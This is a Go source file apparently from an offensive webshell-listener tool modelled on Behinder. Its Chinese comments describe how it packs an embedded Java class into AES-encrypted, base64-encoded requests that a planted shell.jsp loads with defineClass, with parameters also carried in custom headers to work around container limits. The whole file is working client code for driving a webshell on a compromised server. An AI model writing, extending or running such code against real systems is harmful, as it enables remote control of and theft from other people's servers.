package payload

import (
	_ "embed"

	"xuantong/webshelllistener/engines/behinder/codec"
)

// jspClass 是编好的 U.class（Java 5 版本号 49，只用 JDK 自带类，反射访问
// PageContext，因此不依赖任何 servlet-api）。
//
//go:embed assets/U.class
var jspClass []byte

// buildJSP 组装 JSP 请求：
//
//	请求体 = base64(AES-128-ECB(U.class)) + "\n" + base64(参数块)
//
// shell.jsp 只 `readLine()` 读第一行去 defineClass，所以第二行留给载荷自己
// 再 readLine 取参数——这样大块文件也不用挤进请求头（Tomcat 头部上限 8KB）。
// 同时把参数块放一份进 X-Bh-P：万一容器不支持二次读流，载荷还能从头上拿到
// 短参数（分片上限见 ChunkLimit）。
func buildJSP(c *codec.Codec, blob string) (*Request, error) {
	body, err := c.Encode(jspClass)
	if err != nil {
		return nil, err
	}
	body = append(body, '\n')
	body = append(body, blob...)

	hdr := map[string]string{"X-Bh-K": c.Key()}
	if len(blob) <= 4096 {
		hdr["X-Bh-P"] = blob
	}
	return &Request{Body: body, Headers: hdr}, nil
}
